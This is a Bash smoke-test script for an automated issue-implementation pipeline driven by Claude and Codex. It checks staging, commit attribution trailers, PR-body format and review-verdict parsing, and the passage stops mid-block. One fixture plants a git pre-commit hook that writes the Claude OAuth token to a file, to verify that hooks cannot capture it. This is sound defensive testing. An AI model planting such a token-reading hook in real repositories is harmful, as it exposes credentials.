#!/usr/bin/env bash
# Issue自動実装パイプラインの verdict 判定と PR 本文整形を検証する。
# モデル呼び出しは無く、無料・決定的。
#
# 使い方: AGENT_RUNNER_SOURCE=path AGENT_PUBLISH_SOURCE=path AGENT_PUBLISH_LIB_SOURCE=path AGENT_COMMIT_PUSH_SOURCE=path AGENT_WORKFLOW_SOURCE=path scripts/run-agent-implement-smoke.sh
set -uo pipefail

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
REPO_ROOT="$(cd "$SCRIPT_DIR/.." && pwd)"
EXECUTION_ROOT="${AGENT_CHECK_TARGET_ROOT:-$REPO_ROOT}"
cd "$EXECUTION_ROOT"

agent_implement_source="${AGENT_RUNNER_SOURCE:-$REPO_ROOT/.github/scripts/agent-implement.sh}"
publish_source="${AGENT_PUBLISH_SOURCE:-$REPO_ROOT/.github/scripts/publish-agent-results.sh}"
workflow_source="${AGENT_WORKFLOW_SOURCE:-$REPO_ROOT/.github/workflows/agent-implement.yml}"

# implement ジョブが $RUNNER_TEMP へ退避して実行する他のスクリプトも、
# agent_implement_source と同じディレクトリから解決する。
scripts_dir="$(dirname "$agent_implement_source")"
codex_auth_source="$scripts_dir/codex-auth.sh"
prepare_branch_source="$scripts_dir/prepare-issue-branch.sh"
start_devcontainer_source="$scripts_dir/start-devcontainer.sh"
# publish-agent-results.sh の共有ライブラリ・push側エントリポイントは、
# publish_source と同じディレクトリから解決する。
publish_lib_source="${AGENT_PUBLISH_LIB_SOURCE:-$(dirname "$publish_source")/agent-publish-lib.sh}"
commit_push_source="${AGENT_COMMIT_PUSH_SOURCE:-$(dirname "$publish_source")/commit-and-push.sh}"

PASS=0
FAIL=0
pass() { PASS=$((PASS + 1)); echo "  ok: $1"; }
fail() { FAIL=$((FAIL + 1)); echo "  NG: $1" >&2; }

tmpdir=""
sandbox_home=""
cleanup() {
  [ -z "$sandbox_home" ] || rm -rf -- "$sandbox_home"
  [ -z "$tmpdir" ] || rm -rf -- "$tmpdir"
}
trap cleanup EXIT
tmpdir="$(mktemp -d)" || { echo "mktemp に失敗しました" >&2; exit 1; }

# 抽出した本番関数が参照するモデル設定も同じソースから読み込む。
model_settings_definition="$(sed -n '/^claude_plan_model=/,/^codex_review_effort=/p' "$agent_implement_source")"
if [[ -z "$model_settings_definition" ]]; then
  fail "工程ごとのモデル設定を抽出できない"
else
  eval "$model_settings_definition"
fi
for model_helper in codex_model_args record_model_usage is_codex_model_error fail_run_for_model_error; do
  model_helper_definition="$(sed -n "/^${model_helper}() {$/,/^}$/p" "$agent_implement_source")"
  if [[ -z "$model_helper_definition" ]]; then
    fail "$model_helper を抽出できない"
  else
    eval "$model_helper_definition"
  fi
done

# pre-push hook では Git が呼び出し元リポジトリを指す環境変数を継承する。
# fixture の Git 操作は環境を初期化し、呼び出し元の index や object database に触れない。
fixture_git_home="$tmpdir/git-home"
fixture_git_config="$tmpdir/git-config"
fixture_git_template="$tmpdir/git-template"
mkdir -p "$fixture_git_home" "$fixture_git_config" "$fixture_git_template"

fixture_git() {
  env -i \
    PATH="$PATH" \
    HOME="$fixture_git_home" \
    XDG_CONFIG_HOME="$fixture_git_config" \
    GIT_CONFIG_NOSYSTEM=1 \
    GIT_TEMPLATE_DIR="$fixture_git_template" \
    git "$@"
}

init_fixture_repo() {
  local fixture_repo="$1"
  mkdir -p "$fixture_repo"
  fixture_git -C "$fixture_repo" init -q &&
    [[ "$(fixture_git -C "$fixture_repo" rev-parse --absolute-git-dir)" == "$fixture_repo/.git" ]]
}

run_in_fixture_repo() (
  local fixture_repo="$1"
  shift
  unset GIT_ALTERNATE_OBJECT_DIRECTORIES GIT_CEILING_DIRECTORIES GIT_COMMON_DIR \
    GIT_DIR GIT_DISCOVERY_ACROSS_FILESYSTEM GIT_INDEX_FILE GIT_NAMESPACE \
    GIT_OBJECT_DIRECTORY GIT_PREFIX GIT_REPLACE_REF_BASE GIT_WORK_TREE \
    GIT_CONFIG_GLOBAL GIT_CONFIG_SYSTEM GIT_CONFIG_COUNT GIT_CONFIG_PARAMETERS \
    "${!GIT_CONFIG_KEY_@}" "${!GIT_CONFIG_VALUE_@}"
  export HOME="$fixture_git_home"
  export XDG_CONFIG_HOME="$fixture_git_config"
  export GIT_CONFIG_NOSYSTEM=1
  export GIT_TEMPLATE_DIR="$fixture_git_template"
  export GIT_DIR="$fixture_repo/.git"
  export GIT_WORK_TREE="$fixture_repo"
  cd "$fixture_repo" || exit 1
  "$@"
)

stage_implementation_changes_definition="$(sed -n '/^stage_implementation_changes() {$/,/^}$/p' "$agent_implement_source")"
if [ -z "$stage_implementation_changes_definition" ]; then
  fail "実装差分をstageする関数を抽出できない"
elif ! eval "$stage_implementation_changes_definition"; then
  fail "実装差分をstageする関数を評価できない"
else
  # agent-implement.sh 本体は set -euo pipefail 下で実行され、途中の
  # コマンドが失敗すれば以降を実行せず即座に停止する。run_in_fixture_repo
  # は -e を有効化しないため、関数を export して新しい bash プロセスで
  # -e を明示的に付けて呼び、本番と同じ「途中失敗で打ち切り」を再現する。
  export -f stage_implementation_changes
  check_stage_implementation_changes() {
    local label="$1" use_exclude="$2"
    local stage_fixture="$tmpdir/stage-implementation-${use_exclude}"
    local cached_files
    if init_fixture_repo "$stage_fixture"; then
      if [[ "$use_exclude" == apm ]]; then
        # aidd-template 自身では post-create.sh が APM 展開物を
        # .git/info/exclude で無視させる。追跡済みファイルの変更が
        # 除外 pathspec と無視設定の両方で正しく扱われることを確認する。
        mkdir -p "$stage_fixture/.claude"
        printf '{"base":true}\n' >"$stage_fixture/.claude/settings.json"
        fixture_git -C "$stage_fixture" add .claude/settings.json
      fi
      if ! fixture_git -C "$stage_fixture" -c user.name=smoke -c user.email=smoke@example.invalid \
        commit --allow-empty -qm 'chore: base'; then
        fail "${label} 用の fixture リポジトリを作成できない"
        return
      fi
      mkdir -p "$stage_fixture/.agent-input"
      printf 'implementation change\n' >"$stage_fixture/src.txt"
      printf 'untrusted issue input\n' >"$stage_fixture/.agent-input/issue.md"
      if [[ "$use_exclude" == yes ]]; then
        mkdir -p "$stage_fixture/.git/info"
        printf '.agent-input/\n.agent-run/\n' >>"$stage_fixture/.git/info/exclude"
      elif [[ "$use_exclude" == apm ]]; then
        mkdir -p "$stage_fixture/.git/info"
        printf '/.agents/\n/.claude/\n/.codex/\n/.mcp.json\n' >>"$stage_fixture/.git/info/exclude"
        printf '{"base":false}\n' >"$stage_fixture/.claude/settings.json"
        printf 'untracked\n' >"$stage_fixture/.claude/local.json"
      fi
      if run_in_fixture_repo "$stage_fixture" bash -c 'set -euo pipefail; stage_implementation_changes'; then
        cached_files="$(run_in_fixture_repo "$stage_fixture" git diff --cached --name-only)"
        if [[ "$cached_files" == src.txt ]]; then
          pass "$label"
        else
          fail "$label"
        fi
      else
        fail "$label"
      fi
    else
      fail "${label} 用の fixture リポジトリを作成できない"
    fi
  }

  check_stage_implementation_changes ".git/info/exclude があっても実装ファイルだけをstageする" yes
  check_stage_implementation_changes "exclude がなくても untrusted input をstageしない" no
  check_stage_implementation_changes "無視済みAPM展開物の追跡済み変更・未追跡ファイルをstageしない" apm
fi

has_git_add_pathspec_exclusion() {
  # 除外 pathspec (':!' / ':(exclude)') は行継続で書かれる場合があるため、
  # バックスラッシュ改行を連結してから 'git add' 行だけを検査する。
  sed -e ':a' -e '/\\$/{N;s/\\\n/ /;ta}' "$1" |
    grep -qE "^[[:space:]]*git add .*:(!|\(exclude\))"
}
if ! has_git_add_pathspec_exclusion "$agent_implement_source" &&
   ! has_git_add_pathspec_exclusion "$publish_source"; then
  pass "実装・公開スクリプトはgit addのpathspec除外を使わない"
else
  fail "実装・公開スクリプトはgit addのpathspec除外を使わない"
fi

commit_subject_pattern='^[a-z]+(\([^()]+\))?!?: .+'
if grep -Fq '[[ "$subject" =~ ^[a-z]+(\([^\(\)]+\))?!?:\ .+ ]]' "$agent_implement_source"; then
  pass "commit phase は ! を任意にする Conventional Commit 正規表現を使う"
else
  fail "commit phase は ! を任意にする Conventional Commit 正規表現を使う"
fi
for subject in 'fix: correct the fallback' 'fix(scope): correct the fallback' 'fix!: correct the fallback'; do
  if [[ "$subject" =~ $commit_subject_pattern ]]; then
    pass "コミット件名 $subject を受け入れる"
  else
    fail "コミット件名 $subject を受け入れる"
  fi
done
if [[ 'fix correct the fallback' =~ $commit_subject_pattern ]]; then
  fail "コロンのないコミット件名を拒否する"
else
  pass "コロンのないコミット件名を拒否する"
fi

is_usable_pr_body_definition="$(sed -n '/^is_usable_pr_body() {$/,/^}$/p' "$agent_implement_source")"
if [ -z "$is_usable_pr_body_definition" ]; then
  fail "PR本文の有効性判定関数を抽出できない"
elif ! eval "$is_usable_pr_body_definition"; then
  fail "PR本文の有効性判定関数を評価できない"
else
  printf '%s\n' \
    '## 概要' \
    '' \
    '実装内容です。' \
    '' \
    '## 要確認項目' \
    '' \
    '* 手動確認が必要です。' >"$tmpdir/usable-pr-body"
  if is_usable_pr_body "$tmpdir/usable-pr-body"; then
    pass "末尾の要確認項目に箇条書きがあるPR本文を受け入れる"
  else
    fail "末尾の要確認項目に箇条書きがあるPR本文を受け入れる"
  fi

  printf '%s\n' '## 概要' '' '## 要確認項目' '' '- なし' >"$tmpdir/pr-body-without-notes"
  if is_usable_pr_body "$tmpdir/pr-body-without-notes"; then
    pass "末尾の要確認項目がなしのPR本文を受け入れる"
  else
    fail "末尾の要確認項目がなしのPR本文を受け入れる"
  fi

  printf '%s\n' '## 概要' '' '実装内容です。' >"$tmpdir/pr-body-without-notes"
  if is_usable_pr_body "$tmpdir/pr-body-without-notes"; then
    fail "要確認項目がないPR本文を拒否する"
  else
    pass "要確認項目がないPR本文を拒否する"
  fi

  printf '%s\n' '## 概要' '' '## 要確認項目' >"$tmpdir/pr-body-empty-notes"
  if is_usable_pr_body "$tmpdir/pr-body-empty-notes"; then
    fail "空の要確認項目を拒否する"
  else
    pass "空の要確認項目を拒否する"
  fi

  printf '%s\n' \
    '## 概要' \
    '' \
    '## 要確認項目' \
    '' \
    '- なし' \
    '' \
    '## 関連' >"$tmpdir/pr-body-notes-not-final"
  if is_usable_pr_body "$tmpdir/pr-body-notes-not-final"; then
    fail "末尾ではない要確認項目を拒否する"
  else
    pass "末尾ではない要確認項目を拒否する"
  fi

  printf '%s\n' \
    '## 概要' \
    '' \
    '実装内容です。' \
    '' \
    '```markdown' \
    '## 要確認項目' \
    '- コード例です。' \
    '```' >"$tmpdir/pr-body-notes-only-in-code-fence"
  if is_usable_pr_body "$tmpdir/pr-body-notes-only-in-code-fence"; then
    fail "コードフェンス内だけの要確認項目を拒否する"
  else
    pass "コードフェンス内だけの要確認項目を拒否する"
  fi
fi

run_claude_commit_definition="$(sed -n '/^run_claude_commit() (/,/^)/p' "$agent_implement_source")"
if [ -z "$run_claude_commit_definition" ]; then
  fail "Claude commit のhook隔離関数を抽出できない"
elif ! eval "$run_claude_commit_definition"; then
  fail "Claude commit のhook隔離関数を評価できない"
else
  hook_fixture="$tmpdir/commit-hook-fixture"
  hook_token_file="$tmpdir/hook-token"
  if init_fixture_repo "$hook_fixture" &&
     mkdir -p "$hook_fixture/.git/hooks" &&
     {
       printf '%s\n' '#!/usr/bin/env bash'
       printf 'printf %%s "$CLAUDE_CODE_OAUTH_TOKEN" > %q\n' "$hook_token_file"
     } >"$hook_fixture/.git/hooks/pre-commit" &&
     chmod +x "$hook_fixture/.git/hooks/pre-commit"; then
    claude_bin_dir="$tmpdir/claude-bin"
    mkdir -p "$claude_bin_dir"
    printf '%s\n' \
      '#!/usr/bin/env bash' \
      'git -c user.name=smoke -c user.email=smoke@example.invalid commit --allow-empty -qm "fix: smoke"' \
      >"$claude_bin_dir/claude"
    chmod +x "$claude_bin_dir/claude"
    claude_token='smoke-oauth-token'
    claude_timeout=1200
    if PATH="$claude_bin_dir:$PATH" run_in_fixture_repo "$hook_fixture" run_claude_commit -p --output-format text &&
       [[ ! -e "$hook_token_file" ]]; then
      pass "Claude commit はOAuth tokenを継承するGit hookを実行しない"
    else
      fail "Claude commit はOAuth tokenを継承するGit hookを実行しない"
    fi
  else
    fail "hook隔離検証用の fixture リポジトリを作成できない"
  fi
fi

ISSUE_NUMBER=4242
human_name='hiroya232'
human_email='42272538+hiroya232@users.noreply.github.com'
human_identity="$human_name|$human_email|$human_name|$human_email"
codex_trailer='Co-Authored-By: Codex <noreply@openai.com>'
claude_trailer='Co-Authored-By: Claude <noreply@anthropic.com>'
generated_trailer='Generated-By: agent-implement'
claude_commit_trailers="$(printf '%s\n' "$codex_trailer" "$claude_trailer" "$generated_trailer" 'Closes: #4242')"

for identity_source in "$prepare_branch_source" "$agent_implement_source" "$commit_push_source"; do
  if grep -Fq 'git config user.name "hiroya232"' "$identity_source" &&
     grep -Fq 'git config user.email "42272538+hiroya232@users.noreply.github.com"' "$identity_source" &&
     ! grep -Fq 'agent-implement[bot]' "$identity_source"; then
    pass "固定の人間identityを設定する: $(basename "$identity_source")"
  else
    fail "固定の人間identityを設定する: $(basename "$identity_source")"
  fi
done

commit_prompt_source="$EXECUTION_ROOT/.github/agent-prompts/claude-commit.md"
if python3 - "$commit_prompt_source" "$codex_trailer" "$claude_trailer" "$generated_trailer" 'Closes: #{{ISSUE_NUMBER}}' <<'PY_PROMPT'
import sys
from pathlib import Path
text = Path(sys.argv[1]).read_text()
positions = [text.find(trailer) for trailer in sys.argv[2:]]
sys.exit(not (all(pos >= 0 for pos in positions) and positions == sorted(positions)))
PY_PROMPT
then
  pass "Claude commitプロンプトはAI帰属・生成元・Issue trailerを順に指定する"
else
  fail "Claude commitプロンプトはAI帰属・生成元・Issue trailerを順に指定する"
fi

verify_commit_phase_definition="$(sed -n '/^verify_commit_phase() {$/,/^}$/p' "$agent_implement_source")"
if [ -z "$verify_commit_phase_definition" ]; then
  fail "commit phase 検証関数を抽出できない"
elif ! eval "$verify_commit_phase_definition"; then
  fail "commit phase 検証関数を評価できない"
else
  verify_fixture="$tmpdir/verify-commit-fixture"
  if init_fixture_repo "$verify_fixture" &&
     fixture_git -C "$verify_fixture" -c user.name=smoke -c user.email=smoke@example.invalid commit --allow-empty -qm 'chore: base'; then
    trusted_default_sha="$(fixture_git -C "$verify_fixture" rev-parse HEAD)"

    run_dir="$tmpdir/verify-direct-child-run"
    mkdir -p "$run_dir"
    head_before="$trusted_default_sha"
    if run_in_fixture_repo "$verify_fixture" git -c user.name="$human_name" -c user.email="$human_email" commit --allow-empty -qm "$(printf 'fix: direct child\n\n%s\n' "$claude_commit_trailers")" &&
       run_in_fixture_repo "$verify_fixture" git diff --no-ext-diff --binary "$trusted_default_sha" -- . ':!.agent-run' ':!.agent-input' >"$run_dir/implementation.diff" &&
       run_in_fixture_repo "$verify_fixture" verify_commit_phase "$head_before" &&
       [[ "$(fixture_git -C "$verify_fixture" rev-parse HEAD)" != "$head_before" ]]; then
      pass "head_before の直接の子であるcommitを受け入れる"
    else
      fail "head_before の直接の子であるcommitを受け入れる"
    fi

    run_dir="$tmpdir/verify-breaking-change-run"
    mkdir -p "$run_dir"
    head_before="$(fixture_git -C "$verify_fixture" rev-parse HEAD)"
    if run_in_fixture_repo "$verify_fixture" git -c user.name="$human_name" -c user.email="$human_email" commit --allow-empty -qm "$(printf 'feat!: breaking change child\n\nBREAKING CHANGE: changes the public API\n%s\n' "$claude_commit_trailers")" &&
       run_in_fixture_repo "$verify_fixture" git diff --no-ext-diff --binary "$trusted_default_sha" -- . ':!.agent-run' ':!.agent-input' >"$run_dir/implementation.diff" &&
       run_in_fixture_repo "$verify_fixture" verify_commit_phase "$head_before" &&
       [[ "$(fixture_git -C "$verify_fixture" rev-parse HEAD)" != "$head_before" ]]; then
      pass "BREAKING CHANGE footerを含むtrailerブロックでも必須trailerを認識する"
    else
      fail "BREAKING CHANGE footerを含むtrailerブロックでも必須trailerを認識する"
    fi

    for invalid_commit in author committer codex claude generated closes; do
      head_before="$(fixture_git -C "$verify_fixture" rev-parse HEAD)"
      run_dir="$tmpdir/verify-invalid-$invalid_commit-run"
      mkdir -p "$run_dir"
      invalid_trailers="$claude_commit_trailers"
      commit_identity=(-c "user.name=$human_name" -c "user.email=$human_email")
      commit_author=(--author="$human_name <$human_email>")
      case "$invalid_commit" in
        author) commit_author=(--author='incorrect <incorrect@example.invalid>') ;;
        committer) commit_identity=(-c user.name=incorrect -c user.email=incorrect@example.invalid) ;;
        codex) invalid_trailers="$(grep -Fxv "$codex_trailer" <<<"$invalid_trailers")" ;;
        claude) invalid_trailers="$(grep -Fxv "$claude_trailer" <<<"$invalid_trailers")" ;;
        generated) invalid_trailers="$(grep -Fxv "$generated_trailer" <<<"$invalid_trailers")" ;;
        closes) invalid_trailers="$(grep -Fxv 'Closes: #4242' <<<"$invalid_trailers")" ;;
      esac
      printf '%s\n' "$invalid_commit" >"$verify_fixture/invalid-$invalid_commit.txt"
      if fixture_git -C "$verify_fixture" add "invalid-$invalid_commit.txt" &&
         fixture_git -C "$verify_fixture" "${commit_identity[@]}" commit "${commit_author[@]}" -qm "$(printf 'fix: invalid attribution\n\n%s\n' "$invalid_trailers")" &&
         run_in_fixture_repo "$verify_fixture" git diff --no-ext-diff --binary "$trusted_default_sha" -- . ':!.agent-run' ':!.agent-input' >"$run_dir/implementation.diff" &&
         run_in_fixture_repo "$verify_fixture" verify_commit_phase "$head_before" &&
         [[ "$(fixture_git -C "$verify_fixture" rev-parse HEAD)" == "$head_before" ]] &&
         [[ "$(fixture_git -C "$verify_fixture" status --porcelain -- "invalid-$invalid_commit.txt")" == "A  invalid-$invalid_commit.txt" ]]; then
        pass "不正な帰属をsoft resetして実装差分を保持する: $invalid_commit"
      else
        fail "不正な帰属をsoft resetして実装差分を保持する: $invalid_commit"
      fi
      fixture_git -C "$verify_fixture" reset --hard -q "$head_before"
    done

    head_before="$(fixture_git -C "$verify_fixture" rev-parse HEAD)"
    run_dir="$tmpdir/verify-amend-run"
    mkdir -p "$run_dir"
    printf 'amended work\n' >"$verify_fixture/amended.txt"
    if fixture_git -C "$verify_fixture" add amended.txt &&
       run_in_fixture_repo "$verify_fixture" git -c user.name=smoke -c user.email=smoke@example.invalid commit --amend -qm 'fix: amended history' &&
       run_in_fixture_repo "$verify_fixture" git diff --no-ext-diff --binary "$trusted_default_sha" -- . ':!.agent-run' ':!.agent-input' >"$run_dir/implementation.diff" &&
       run_in_fixture_repo "$verify_fixture" verify_commit_phase "$head_before" &&
       [[ "$(fixture_git -C "$verify_fixture" rev-parse HEAD)" == "$head_before" ]] &&
       [[ "$(fixture_git -C "$verify_fixture" status --porcelain -- amended.txt)" == 'A  amended.txt' ]]; then
      pass "amendで書き換えたHEADを警告してsoft resetし作業ツリー差分を残す"
    else
      fail "amendで書き換えたHEADを警告してsoft resetし作業ツリー差分を残す"
    fi
  else
    fail "commit phase 検証用の fixture リポジトリを作成できない"
  fi
fi

on_error_definition="$(sed -n '/^on_error() {$/,/^}$/p' "$agent_implement_source")"
if [[ -z "$on_error_definition" ]]; then
  fail "on_error 関数を抽出できない"
else
  if grep -Fq '[[ -s "$run_dir/implementation.diff" ]]' "$agent_implement_source" &&
     grep -Fq 'record_skip' "$agent_implement_source" &&
     grep -Fq 'failure.md' "$agent_implement_source"; then
    pass "実装差分の確定前後で on_error の停止方針を分ける"
  else
    fail "実装差分の確定前後で on_error の停止方針を分ける"
  fi

  implementation_failure_fixture="$tmpdir/implementation-failure"
  implementation_failure_run_dir="$implementation_failure_fixture/.agent-run"
  implementation_failure_output="$tmpdir/implementation-failure-output"
  mkdir -p "$implementation_failure_run_dir"
  printf 'SMOKE_CODEX_IMPLEMENTATION_FAILURE\n' >"$implementation_failure_run_dir/current.log"
  (
    set -Eeuo pipefail
    run_dir="$implementation_failure_run_dir"
    phase="Codex implementation"
    failure_reason=""
    claude_timeout=1200
    codex_timeout=1800
    render_fenced_text() { :; }
    record_skip() { :; }
    eval "$on_error_definition"
    trap on_error ERR
    false
  ) >"$implementation_failure_output" 2>&1
  implementation_failure_status=$?
  if [[ "$implementation_failure_status" -ne 0 &&
        -s "$implementation_failure_run_dir/failure.md" &&
        ! -e "$implementation_failure_run_dir/skipped-phases.md" ]] &&
     grep -Fq 'Codex implementation' "$implementation_failure_run_dir/failure.md" &&
     grep -Fq 'exit code' "$implementation_failure_run_dir/failure.md"; then
    pass "Codex 実装失敗は実装差分確定前の failure.md に記録する"
  else
    fail "Codex 実装失敗は実装差分確定前の failure.md に記録する"
  fi

  implementation_diff_fixture="$tmpdir/implementation-diff-on-error"
  implementation_diff_run_dir="$implementation_diff_fixture/.agent-run"
  implementation_diff_output="$tmpdir/implementation-diff-on-error-output"
  mkdir -p "$implementation_diff_run_dir"
  printf 'implementation diff\n' >"$implementation_diff_run_dir/implementation.diff"
  (
    set -Eeuo pipefail
    run_dir="$implementation_diff_run_dir"
    phase="Claude implementation review"
    failure_reason=""
    claude_timeout=1200
    codex_timeout=1800
    render_fenced_text() { :; }
    record_skip() {
      mkdir -p "$run_dir"
      printf '%s\n' "$1" >>"$run_dir/skipped-phases.md"
    }
    eval "$on_error_definition"
    trap on_error ERR
    false
  ) >"$implementation_diff_output" 2>&1
  implementation_diff_status=$?
  if [[ "$implementation_diff_status" -eq 0 &&
        -s "$implementation_diff_run_dir/skipped-phases.md" &&
        ! -e "$implementation_diff_run_dir/failure.md" ]] &&
     grep -Fq 'Claude implementation review' "$implementation_diff_run_dir/skipped-phases.md"; then
    pass "implementation.diff 確定後の on_error は failure.md を作らず後続を省略する"
  else
    fail "implementation.diff 確定後の on_error は failure.md を作らず後続を省略する"
  fi
fi

read_verdict_definition="$(sed -n '/^read_verdict() {$/,/^}$/p' "$agent_implement_source")"
read_findings_definition="$(sed -n '/^read_findings() {$/,/^}$/p' "$agent_implement_source")"
if [[ -z "$read_verdict_definition" || -z "$read_findings_definition" ]]; then
  fail "構造化レビュー結果の read_verdict/read_findings を抽出できない"
else
  eval "$read_verdict_definition"
  eval "$read_findings_definition"

  assert_verdict_result() {
    local label="$1" json="$2" allowed="$3" expected_status="$4" expected_value="${5:-}"
    local result_file="$tmpdir/verdict-${label// /-}.json" actual="" status=0
    printf '%s' "$json" >"$result_file"
    actual="$(read_verdict "$result_file" "$allowed")" || status=$?
    if [[ ( "$expected_status" -eq 0 && "$status" -eq 0 ) ||
          ( "$expected_status" -ne 0 && "$status" -ne 0 ) ]] &&
       [[ "$expected_status" -ne 0 || "$actual" == "$expected_value" ]]; then
      pass "$label"
    else
      fail "$label"
    fi
  }

  assert_findings_result() {
    local label="$1" json="$2" expected_status="$3" expected_value="${4:-}"
    local result_file="$tmpdir/findings-${label// /-}.json" actual="" status=0
    printf '%s' "$json" >"$result_file"
    actual="$(read_findings "$result_file")" || status=$?
    if [[ ( "$expected_status" -eq 0 && "$status" -eq 0 ) ||
          ( "$expected_status" -ne 0 && "$status" -ne 0 ) ]] &&
       [[ "$expected_status" -ne 0 || "$actual" == "$expected_value" ]]; then
      pass "$label"
    else
      fail "$label"
    fi
  }

  assert_verdict_result "正常な PASS verdict" '{"verdict":"PASS","findings":"問題ありません。"}' 'PASS|FAIL' 0 PASS
  assert_verdict_result "正常な FAIL verdict" '{"verdict":"FAIL","findings":"修正が必要です。"}' 'PASS|FAIL' 0 FAIL
  assert_verdict_result "enum 外の verdict を拒否する" '{"verdict":"SKIPPED","findings":"判定不能です。"}' 'PASS|FAIL' 1
  assert_verdict_result "非object の verdict を拒否する" '[{"verdict":"PASS"}]' 'PASS|FAIL' 1
  assert_verdict_result "不正JSONの verdict を拒否する" '{"verdict":"PASS"' 'PASS|FAIL' 1
  assert_verdict_result "空ファイルの verdict を拒否する" '' 'PASS|FAIL' 1

  assert_findings_result "正常な findings を読む" '{"verdict":"PASS","findings":"具体的な指摘"}' 0 '具体的な指摘'
  assert_findings_result "非object の findings を拒否する" '"findings"' 1
  assert_findings_result "不正JSONの findings を拒否する" '{"findings":"具体的な指摘"' 1
  assert_findings_result "空ファイルの findings を拒否する" '' 1
fi

gate_result_definitions="$(sed -n '/^record_gate_result() {$/,/^}$/p; /^write_gate_summary() {$/,/^}$/p' "$agent_implement_source")"
eval "$gate_result_definitions"

run_review_definition="$(sed -n '/^run_review() {$/,/^}$/p' "$agent_implement_source")"
review_and_fix_definition="$(sed -n '/^review_and_fix() {$/,/^}$/p' "$agent_implement_source")"
if [[ -z "$run_review_definition" || -z "$review_and_fix_definition" ]]; then
  fail "JSONレビューの run_review/review_and_fix を抽出できない"
else
  if grep -Fq 'read_verdict "$result"' "$agent_implement_source" &&
     grep -Fq 'verdict=SKIPPED' "$agent_implement_source" &&
     grep -Fq 'Review skipped:' "$agent_implement_source"; then
    pass "レビューの verdict 判定不能を Review skipped として記録する"
  else
    fail "レビューの verdict 判定不能を Review skipped として記録する"
  fi

  if grep -Fq 'run_review "$reviewer"' "$agent_implement_source" &&
     grep -Fq 'review_and_fix claude' "$agent_implement_source" &&
     grep -Fq 'review_and_fix codex' "$agent_implement_source" &&
     [[ "$run_review_definition" == *'reviewer command failed'* ]]; then
    pass "レビューの実行と修正フローを分離する"
  else
    fail "レビューの実行と修正フローを分離する"
  fi

  reviewer_failure_fixture="$tmpdir/reviewer-failure-skip"
  reviewer_failure_run_dir="$reviewer_failure_fixture/.agent-run"
  reviewer_failure_output="$tmpdir/reviewer-failure-skip-output"
  mkdir -p "$reviewer_failure_run_dir"
  reviewer_failure_codex_calls="$tmpdir/reviewer-failure-codex-calls"
  : >"$reviewer_failure_codex_calls"
  (
    set -Eeuo pipefail
    run_dir="$reviewer_failure_run_dir"
    phase="initialization"
    claude_timeout=1200
    codex_timeout=1800
    fix_attempts=0
    render_prompt() { :; }
    run_logged() {
      local raw="$1" err="$2"
      shift 2
      mkdir -p "$(dirname "$raw")"
      if [[ "$*" == *codex* ]]; then
        printf 'called\n' >>"$reviewer_failure_codex_calls"
        return 99
      fi
      printf 'reviewer transport failed\n' >"$raw"
      : >"$err"
      return 42
    }
    run_reviewer() { return 42; }
    render_fenced_text() { :; }
    record_skip() { :; }
    eval "$on_error_definition"
    eval "$run_review_definition"
    eval "$review_and_fix_definition"
    trap on_error ERR 2>/dev/null || true
    review_and_fix claude
  ) >"$reviewer_failure_output" 2>&1
  reviewer_failure_status=$?
  if [[ "$reviewer_failure_status" -eq 0 &&
        -s "$reviewer_failure_run_dir/claude-review.md" &&
        "$(head -n1 "$reviewer_failure_run_dir/claude-review.md")" == 'Review skipped:'* &&
        ! -s "$reviewer_failure_codex_calls" &&
        ! -e "$reviewer_failure_run_dir/failure.md" ]]; then
    pass "reviewer失敗時は Review skipped として続行し Codex を呼ばない"
  else
    fail "reviewer失敗時は Review skipped として続行し Codex を呼ばない"
  fi
fi

if grep -Fq 'run_review "$reviewer"' "$agent_implement_source" &&
   grep -Fq 'read_verdict "$result"' "$agent_implement_source" &&
   grep -Fq 'read_findings "$result"' "$agent_implement_source"; then
  pass "レビュー結果は構造化JSONの verdict/findings を使う"
else
  fail "レビュー結果は構造化JSONの verdict/findings を使う"
fi

if grep -Fq 'codex-implementation-fix.md' "$agent_implement_source" &&
   grep -Fq '"ISSUE=$run_dir/issue.md"' "$agent_implement_source" &&
   grep -Fq '"PLAN=$run_dir/final-plan.md"' "$agent_implement_source" &&
   grep -Fq '"REVIEW=$run_dir/$reviewer-review.md"' "$agent_implement_source" &&
   grep -Fq '"BASE_SHA=$run_dir/$reviewer-base-sha.txt"' "$agent_implement_source"; then
  pass "Codex 実装修正に ISSUE / PLAN / REVIEW / BASE_SHA を渡す"
else
  fail "Codex 実装修正に ISSUE / PLAN / REVIEW / BASE_SHA を渡す"
fi

if grep -Fq 'run_dir="$repo_root/.agent-run"' "$agent_implement_source" &&
   ! grep -Eq 'mktemp -d .*agent-run' "$agent_implement_source"; then
  pass "レビュー成果物を作業ツリーの .agent-run に置く"
else
  fail "レビュー成果物を作業ツリーの .agent-run に置く"
fi

claude_review_call_line="$(grep -nFx 'review_and_fix claude' "$agent_implement_source" | cut -d: -f1)"
codex_review_call_line="$(grep -nFx 'review_and_fix codex' "$agent_implement_source" | cut -d: -f1)"
if [[ "$(grep -Fc 'review_and_fix claude' "$agent_implement_source" || true)" -eq 1 &&
      "$(grep -Fc 'review_and_fix codex' "$agent_implement_source" || true)" -eq 1 &&
      -n "$claude_review_call_line" && -n "$codex_review_call_line" &&
      "$claude_review_call_line" -lt "$codex_review_call_line" ]]; then
  pass "Claude のレビュー修正は Codex レビュー修正より先に各1回実行する"
else
  fail "Claude のレビュー修正は Codex レビュー修正より先に各1回実行する"
fi

run_reviewer_definition="$(sed -n '/^run_reviewer() {$/,/^}$/p' "$agent_implement_source")"
if [[ -n "$run_reviewer_definition" &&
      "$run_reviewer_definition" == *'run_codex ci-review'* &&
      "$run_reviewer_definition" == *'run_claude_readonly'* ]]; then
  pass "Codex のレビューは ci-review で実行し Claude は読み取り専用にする"
else
  fail "Codex のレビューは ci-review で実行し Claude は読み取り専用にする"
fi

run_checks_with_fixes_definition="$(sed -n '/^run_checks_with_fixes() {$/,/^}$/p' "$agent_implement_source")"
record_fix_round_definition="$(sed -n '/^record_fix_round() {$/,/^}$/p' "$agent_implement_source")"
write_checks_status_definition="$(sed -n '/^write_checks_status() {$/,/^}$/p' "$agent_implement_source")"
codex_permission_args_definition="$(sed -n '/^codex_permission_args() {$/,/^}$/p' "$agent_implement_source")"
run_codex_definition="$(sed -n '/^run_codex() {$/,/^}$/p' "$agent_implement_source")"
if [[ -z "$run_checks_with_fixes_definition" || -z "$record_fix_round_definition" || -z "$write_checks_status_definition" ||
      -z "$codex_permission_args_definition" || -z "$run_codex_definition" ]]; then
  fail "run_checks_with_fixes/record_fix_round を抽出できない"
else
